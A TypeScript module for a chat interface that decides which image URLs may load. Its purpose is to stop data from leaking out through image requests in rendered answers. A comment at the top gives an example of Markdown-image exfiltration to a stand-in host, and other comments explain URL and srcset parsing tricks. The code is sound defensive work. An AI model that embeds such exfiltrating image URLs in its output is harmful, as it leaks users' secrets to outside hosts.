/**
 * Which images a conversation may load. Drawing an answer fetches every image URL in it, and a
 * URL can carry data out (`![](https://example.test/?q=<the secret>)`), from Markdown as much as
 * from raw `<img>`, `<picture>` or a `srcset`. So an image loads only from an origin the
 * embedding app names, or from a `data:` or `blob:` URL the app made for an attachment; any other
 * is never fetched, and is drawn as a link that names its host. A `srcset` is kept only when it
 * is a simple list of such images (`allowedSrcset`). There is no proxy.
 */

/** The origins images may load from, normalised (`https://assets.sprocket.test`). */
export interface ImagePolicy {
  readonly origins: ReadonlySet<string>;
}

/** No image loads from the network: the default. */
export const NO_IMAGES: ImagePolicy = { origins: new Set() };

/**
 * A policy for `origins`, each an `http(s)://host[:port]` (a path or a trailing slash is ignored).
 * Anything that is not an http or https URL is left out, so a typo allows nothing rather than
 * everything.
 */
export function makeImagePolicy(origins: readonly string[] = []): ImagePolicy {
  const allowed = new Set<string>();
  for (const origin of origins) {
    const url = webAddress(origin);
    if (url !== null) allowed.add(url.origin);
  }
  return { origins: allowed };
}

/** What an absolute web address starts with, written out: a scheme, then `//`. */
const ABSOLUTE_WEB_ADDRESS = /^https?:\/\//i;

/**
 * `value` as an absolute http or https address, or null. It must be written out in full
 * (`https://host/…`): parsed with no base, `https:/host/x` or `https:host/x` reads as that host,
 * while a page resolves it against its own address, so a check of the parsed origin would let
 * a request to the page's own origin through. A relative address would load from there too.
 */
export function webAddress(value: string): URL | null {
  const trimmed = value.trim();
  if (!ABSOLUTE_WEB_ADDRESS.test(trimmed)) return null;
  try {
    const url = new URL(trimmed);
    return url.protocol === 'http:' || url.protocol === 'https:' ? url : null;
  } catch {
    return null;
  }
}

/** Whether `src` may load: an absolute http or https URL on an allowed origin. */
export function imageSourceAllowed(policy: ImagePolicy, src: string): boolean {
  const url = webAddress(src);
  if (url === null) return false;
  // Credentials in the address would be sent to that origin; nobody writes an image that way.
  if (url.username !== '' || url.password !== '') return false;
  return policy.origins.has(url.origin);
}

/**
 * The path of a picture on the conversation's own computer, when `src` is one: an absolute path
 * (`/tmp/shot.png`), as Markdown percent-encoded it. Never `//host/…`, which a page reads as a web
 * address. The page never loads it: the app reads it (`loadLocalImage`).
 */
export function localImagePath(src: string): string | null {
  if (!/^\/[^/\\]/.test(src)) return null;
  try {
    const path = decodeURIComponent(src);
    return /^\/[^/\\]/.test(path) ? path : null;
  } catch {
    return src;
  }
}

/** The ASCII whitespace HTML parts a `srcset` candidate's words on; nothing else is a space. */
const SRCSET_SPACE = /[\t\n\f\r ]+/;

/** What a candidate's URL may hold: no space of any kind, comma, parenthesis or control. */
const SRCSET_URL = /^[^\s,()\p{Cc}]+$/u;

/** A candidate's one descriptor: a width (`640w`) or a pixel density (`2x`, `1.5x`). */
const SRCSET_DESCRIPTOR = /^(?:\d+w|\d+(?:\.\d+)?x)$/;

/** One candidate of a simple `srcset`: its URL and, when it has one, its descriptor. */
export interface SrcsetCandidate {
  readonly url: string;
  readonly descriptor?: string;
}

/**
 * The candidates of `srcset` when it is a simple list, or null. Simple means: split on every
 * comma, each candidate is exactly a URL, or a URL then one width or density descriptor, apart
 * by ASCII whitespace, and no URL holds whitespace, a comma or a parenthesis. HTML's own reading
 * of a `srcset` lets a URL hold commas and a descriptor hold parentheses, and a reader that
 * differs from it in the least (a depth count of parentheses, where HTML lets any `)` close
 * every `(`) checks URLs the browser never uses and passes one it does. A simple list reads one
 * way only, so the policy never reads anything else: whatever is not one is refused whole.
 */
export function simpleSrcset(srcset: string): readonly SrcsetCandidate[] | null {
  const candidates: SrcsetCandidate[] = [];
  for (const part of srcset.split(',')) {
    // Split, never trimmed by a pattern anchored at the end, which a long run of spaces makes
    // slow: a space at either end leaves an empty word there instead.
    const words = part.split(SRCSET_SPACE);
    if (words[0] === '') words.shift();
    if (words.at(-1) === '') words.pop();
    const [url, descriptor, ...rest] = words;
    if (url === undefined || !SRCSET_URL.test(url) || rest.length > 0) return null;
    if (descriptor === undefined) {
      candidates.push({ url });
    } else if (SRCSET_DESCRIPTOR.test(descriptor)) {
      candidates.push({ url, descriptor });
    } else {
      return null;
    }
  }
  return candidates;
}

/**
 * The `srcset` to draw, or null to drop it: `srcset` must be a simple list (`simpleSrcset`)
 * whose every URL may load (`imageSourceAllowed`). It is drawn written out again from what was
 * checked, each address as it was parsed then its descriptor, joined by `, `, so the browser
 * reads the very candidates the policy read however the original was spaced.
 */
export function allowedSrcset(policy: ImagePolicy, srcset: string): string | null {
  const candidates = simpleSrcset(srcset);
  if (candidates === null) return null;
  const drawn: string[] = [];
  for (const { url, descriptor } of candidates) {
    const address = imageSourceAllowed(policy, url) ? webAddress(url) : null;
    if (address === null) return null;
    drawn.push(descriptor === undefined ? address.href : `${address.href} ${descriptor}`);
  }
  return drawn.join(', ');
}

/** The raster formats an attachment's preview may be drawn from. No SVG, no HTML. */
const ATTACHMENT_DATA_URL = /^data:image\/(?:png|jpeg|gif|webp|avif|bmp);base64,[a-z0-9+/=\s]*$/i;

/**
 * Whether `url`, which the app made for an attachment, may be drawn: a `blob:` URL (made by the
 * page itself, `URL.createObjectURL`) or a raster image as a `data:` URL. Neither reaches the
 * network. Markdown never gets this: an agent's `data:` image is refused like any other.
 */
export function attachmentPreviewAllowed(url: string): boolean {
  return url.startsWith('blob:') || ATTACHMENT_DATA_URL.test(url);
}

/** The host a refused image names, or null when its address is not a web address. */
export function imageHost(src: string): string | null {
  return webAddress(src)?.host ?? null;
}
